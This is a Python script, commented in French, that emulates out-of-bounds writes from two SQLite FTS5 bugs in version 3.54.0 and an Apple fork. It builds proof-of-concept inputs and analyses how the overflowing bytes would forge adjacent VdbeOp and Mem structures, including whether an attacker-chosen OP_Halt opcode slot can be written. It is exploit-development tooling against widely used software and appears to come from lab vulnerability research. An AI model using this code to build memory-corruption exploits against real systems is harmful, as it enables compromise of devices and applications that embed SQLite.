#!/usr/bin/env python3
"""framing.py - emule le flux d'octets ecrit hors du tampon `out` par les
Issues 3 et 4 (SQLite 3.54.0 = source du fork Apple 27.3) et analyse le
cadre VdbeOp (40 o) que ces octets forment sur un aOp voisin.

Labo Linux x86_64 seulement (directive d367d03 : aucun test iPhone).

VdbeOp 3.54.0 (SQLITE_ENABLE_STMT_SCANSTATUS) :
  +0 u8 opcode ; +1 i8 p4type ; +2 u16 p5 ; +4 i32 p1 ; +8 i32 p2 ;
  +12 i32 p3 ; +16 u64 p4 ; +24 u64 nExec ; +32 u64 nCycle  = 40 o.
Mem vanilla 3.54.0 (56 o) : u +0, z +8, n +16, flags +20, enc +22,
  eSubtype +23, db +24, szMalloc +32, uTemp +36, zMalloc +40, xDel +48.
"""
import struct

# ---------------------------------------------------------------- varints ----
def getvarint64(p, i):
    """SQLite varint 64 bits (1..9 octets).  Retourne (n, v)."""
    v = 0
    n = 0
    while True:
        b = p[i + n]
        n += 1
        if n <= 8:
            v = ((v << 7) | (b & 0x7F)) & 0xFFFFFFFFFFFFFFFF
        else:
            v = ((v << 8) | b) & 0xFFFFFFFFFFFFFFFF
        if not (b & 0x80) or n >= 9:
            break
    return n, v


def getvarint32(p, i):
    """fts5GetVarint32 : 1..3 octets -> valeur ; 4..9 octets -> v64 & 0x7fffffff."""
    n, v = getvarint64(p, i)
    if n > 3:
        v &= 0x7FFFFFFF
    return n, v


def putvarint(v):
    """sqlite3Fts5PutVarint (v : entier signe ou non, 64 bits)."""
    v &= 0xFFFFFFFFFFFFFFFF
    out = bytearray()
    if v <= 0x7F:
        return bytes([v])
    if v <= 0x3FFF:
        return bytes([((v >> 7) & 0x7F) | 0x80, v & 0x7F])
    if v & 0xFF00000000000000:
        p = bytearray(9)
        p[8] = v & 0xFF
        v >>= 8
        for i in range(7, -1, -1):
            p[i] = (v & 0x7F) | 0x80
            v >>= 7
        return bytes(p)
    groups = []
    while v:
        groups.append(v & 0x7F)
        v >>= 7
    groups.reverse()
    return bytes([(g | 0x80) for g in groups[:-1]] + [groups[-1]])


def s32(x):
    x &= 0xFFFFFFFF
    return x - (1 << 32) if x & 0x80000000 else x


# --------------------------------------------------- Issue 3 : filtre colset --
def filter_cb(p, nChunk, est, colset, out):
    """fts5PoslistFilterCallback (3.54.0) - p inclut la queue lisible au-dela
    de nChunk (pgidx).  Modifie out (bytearray) ; retourne eState."""
    i = 0
    iStart = 0
    if est == 2:
        n, v = getvarint32(p, i)
        i += n
        if v in colset:
            est = 1
            out.append(0x01)          # fts5BufferSafeAppendVarint(pCtx->pBuf, 1)
        else:
            est = 0
    while True:
        while i < nChunk and p[i] != 0x01:
            iEnd = i + 9
            while True:
                b = p[i]
                i += 1
                if not (b & 0x80) or not (i < iEnd):
                    break
        if est:
            out += p[iStart:i]
        if i < nChunk:
            iStart = i
            i += 1
            if i >= nChunk:
                est = 2
            else:
                n, v = getvarint32(p, i)
                i += n
                est = 1 if v in colset else 0
                if est:
                    out += p[iStart:i]
                    iStart = i
        if not (i < nChunk):
            break
    return est


def emit_issue3(pages, npos=1016, est=1, colset=(0, 2)):
    """pages : liste de (p, nChunk) ; p = octets lisibles a partir du chunk
    (chunk + pgidx).  Retourne (octets emis, etat final)."""
    out = bytearray()
    nRem = npos
    for p, declared in pages:
        if nRem <= 0:
            break
        nChunk = min(nRem, declared)
        est = filter_cb(p, nChunk, est, colset, out)
        nRem -= nChunk
    return bytes(out), est, nRem


def issue3_pages(npages=252, npos=1016, unit=None):
    """Pages du PoC issue3 de gen_steer.issue3 (npages total, >= 2)."""
    if unit is None:
        unit = bytes.fromhex("000000080202018080808002")
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + varint_steer(nsz) + b"\x02" * 12
    szleaf = 4 + len(body)
    page1 = szleaf.to_bytes(4, "big") + body + b"\x04"
    # iLeafOffset de la poslist dans la page 1 : 4 (szLeaf) + 1 (taille terme)
    # + 6 (terme) + 1 (marqueur) + varint(nsz) ; nChunk = szLeaf - iLeafOffset = 12
    io = 14
    pages = [(page1[io:] + b"\x00" * 8, szleaf - io)]
    for _ in range(npages - 1):
        pages.append((unit[4:] + b"\x00" * 8, int.from_bytes(unit[0:4], "big") - 4))
    return pages


def varint_steer(v):
    groups = []
    while True:
        groups.append(v & 0x7F)
        v >>= 7
        if not v:
            break
    groups.reverse()
    return bytes([(g | 0x80) if i < len(groups) - 1 else g
                  for i, g in enumerate(groups)])


def unit_issue3(b0=0x02, b1=0x02, c=0x02):
    """Unite emise par page standard (cf. PoC) : [b0 b1 01 80 80 80 80 c].
    Contraintes : b0,b1 != 0x01 (sinon autre decoupage) ; c = colonne du
    colset ; chunk[3] et pgidx[0..2] = 0x80, pgidx[3] = c."""
    return bytes([b0, b1, 0x01, 0x80, 0x80, 0x80, 0x80, c])


# ---------------------------------------------- Issue 4 : offsets (detail=col) --
def offsets_cb(chunk, nChunk, iRead, iWrite, colset, out):
    """fts5PoslistOffsetsCallback (3.54.0)."""
    i = 0
    while i < nChunk:
        n, v = getvarint32(chunk, i)
        i += n
        iVal = s32(v + iRead - 2)
        iRead = iVal
        if iVal in colset:
            out += putvarint(s32(iVal + 2 - iWrite))
            iWrite = iVal
    return iRead, iWrite


def emit_issue4(chunks, colset, iRead=0, iWrite=0):
    """chunks : liste d'octets (pages de la poslist).  Retourne octets emis."""
    out = bytearray()
    for ch in chunks:
        iRead, iWrite = offsets_cb(ch, len(ch), iRead, iWrite, colset, out)
    return bytes(out), iRead, iWrite


def issue4_poc_chunk(nrep=338):
    return b"\x05\x00\x01" * nrep


# ------------------------------------------------------- cadre VdbeOp / Mem --
def slot_bytes(unit, phase):
    """40 octets d'un slot VdbeOp (ou d'un Mem) pour une unite periodique."""
    n = len(unit)
    return bytes(unit[(phase + j) % n] for j in range(40))


def parse_slot(b):
    return {
        "opcode": b[0],
        "p4type": struct.unpack("<b", b[1:2])[0],
        "p5": struct.unpack("<H", b[2:4])[0],
        "p1": struct.unpack("<i", b[4:8])[0],
        "p2": struct.unpack("<i", b[8:12])[0],
        "p3": struct.unpack("<i", b[12:16])[0],
        "p4": struct.unpack("<Q", b[16:24])[0],
        "nExec": struct.unpack("<Q", b[24:32])[0],
        "nCycle": struct.unpack("<Q", b[32:40])[0],
    }


def parse_mem(b):
    return {
        "u": struct.unpack("<Q", b[0:8])[0],
        "z": struct.unpack("<Q", b[8:16])[0],
        "n": struct.unpack("<i", b[16:20])[0],
        "flags": struct.unpack("<H", b[20:22])[0],
        "enc": b[22],
        "eSubtype": b[23],
        "db": struct.unpack("<Q", b[24:32])[0],
        "szMalloc": struct.unpack("<i", b[32:36])[0],
        "uTemp": struct.unpack("<I", b[36:40])[0],
        "zMalloc": struct.unpack("<Q", b[40:48])[0],
        "xDel": struct.unpack("<Q", b[48:56])[0],
    }


def is_canonical_x86(u):
    """Adresse canonique x86-64 (bits 63..47 tous egaux au bit 47)."""
    return (u >> 47) in (0, 0x1FFFF)


def issue3_phase_table(b0=0x47, b1=0x00, c=0x00):
    """Table des 8 phases de l'unite Issue 3 [b0 b1 01 80 80 80 80 c]."""
    u = unit_issue3(b0, b1, c)
    rows = []
    for ph in range(8):
        sb = slot_bytes(u, ph)
        f = parse_slot(sb)
        f["phase"] = ph
        f["rot"] = sb[:8].hex()
        rows.append(f)
    return rows


def issue4_poc_phase_table():
    """Table des 10 phases du motif PoC Issue 4 : [05 ff*9]."""
    u = bytes([0x05] + [0xFF] * 9)
    rows = []
    for ph in range(10):
        sb = slot_bytes(u, ph)
        f = parse_slot(sb)
        f["phase"] = ph
        f["rot"] = sb[:10].hex()
        rows.append(f)
    return rows


def halt_slot_bytes(p4type=0, p1=0, p2=0, p3=0, p4=0, p5=0):
    b = bytearray(40)
    b[0] = 71                  # OP_Halt (3.54.0)
    b[1] = p4type & 0xFF
    struct.pack_into("<H", b, 2, p5 & 0xFFFF)
    struct.pack_into("<i", b, 4, p1)
    struct.pack_into("<i", b, 8, p2)
    struct.pack_into("<i", b, 12, p3)
    struct.pack_into("<Q", b, 16, p4 & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def can_emit_issue4(target, nCol, w_start=None, colset=None):
    """Peut-on emettre `target` comme flux de sortie de l'Issue 4 (detail=column)
    avec nCol colonnes (colset = 0..nCol-1) ?  Modele : chaque octet/varint du
    flux est un delta d = w_k + 2 - w_{k-1} (w = valeur de colonne ecrite,
    0 <= w < nCol) ; le flux est decoupe en varints SQLite (1 a 9 octets).
    Retourne (ok, liste des w) ; on suppose que l'attaquant peut fournir les
    varints d'entree correspondants (v_k = w_k + 2 - iVal, iVal = w_{k-1} si
    aucune etape sautee) et pomper w avant la cible via des octets > 2."""
    if colset is None:
        colset = set(range(nCol))
    # decoupage deterministe en varints : un octet < 0x80 termine un varint
    deltas = []
    i = 0
    while i < len(target):
        n, v = getvarint64(target, i)
        if n == 9:
            # 9 octets = valeur 64 bits ; signee pour le delta
            d = v - (1 << 64) if v & (1 << 63) else v
        else:
            d = v
        deltas.append(d)
        i += n
    # etat w avant la cible : on peut le choisir dans [0, nCol-1]
    lo = 0
    hi = nCol - 1
    # contrainte : w_k = w_{k-1} + d - 2 doit rester dans colset
    # on propage l'intervalle des w_start possibles
    ok_w = None
    for w_start in range(nCol):
        w = w_start
        good = True
        seq = []
        for d in deltas:
            w = w + d - 2
            if w not in colset:
                good = False
                break
            seq.append(w)
        if good:
            ok_w = (w_start, seq)
            break
    if ok_w is None:
        return False, None
    return True, ok_w


if __name__ == "__main__":
    # auto-test rapide
    pages = issue3_pages(252)
    st, est, nrem = emit_issue3(pages)
    print("issue3: len=%d est=%d nrem=%d" % (len(st), est, nrem))
    print("  [0:12]  =", st[:12].hex())
    print("  [12:20] =", st[12:20].hex())
    print("  [1024:1056] =", st[1024:1056].hex())
    print("  [888:944]   =", st[888:944].hex())
    mem = parse_mem(st[888:944])
    print("  Mem aVar[0] db=%#x flags=%#x szMalloc=%#x xDel=%#x" % (
        mem["db"], mem["flags"], mem["szMalloc"], mem["xDel"]))
    out, ir, iw = emit_issue4([issue4_poc_chunk(338)], set((0, 3)))
    print("issue4: len=%d iRead=%d iWrite=%d" % (len(out), ir, iw))
    print("  [0:20] =", out[:20].hex())
    print("  [1024:1056] =", out[1024:1056].hex())
    mem4 = parse_mem(out[888:944])
    print("  Mem aVar[0] db=%#x flags=%#x" % (mem4["db"], mem4["flags"]))
    print("--- Issue 3 phases (b0=0x47 b1=0 c=0) ---")
    for r in issue3_phase_table():
        print("  P%d rot=%s op=%#04x p4t=%d p5=%#06x p1=%#x p2=%#x p3=%#x p4=%#x" % (
            r["phase"], r["rot"], r["opcode"], r["p4type"], r["p5"], r["p1"],
            r["p2"], r["p3"], r["p4"]))
    print("--- Issue 4 PoC phases ---")
    for r in issue4_poc_phase_table():
        print("  P%d op=%#04x p4t=%d p5=%#06x p1=%#x p2=%#x p3=%#x p4=%#x" % (
            r["phase"], r["opcode"], r["p4type"], r["p5"], r["p1"],
            r["p2"], r["p3"], r["p4"]))
    hs = halt_slot_bytes()
    for nc in (79, 80, 200):
        ok, w = can_emit_issue4(hs, nc)
        print("Halt slot emettable (Issue 4 generalise, nCol=%d) : %s %s" % (
            nc, ok, (w[0] if ok else "")))
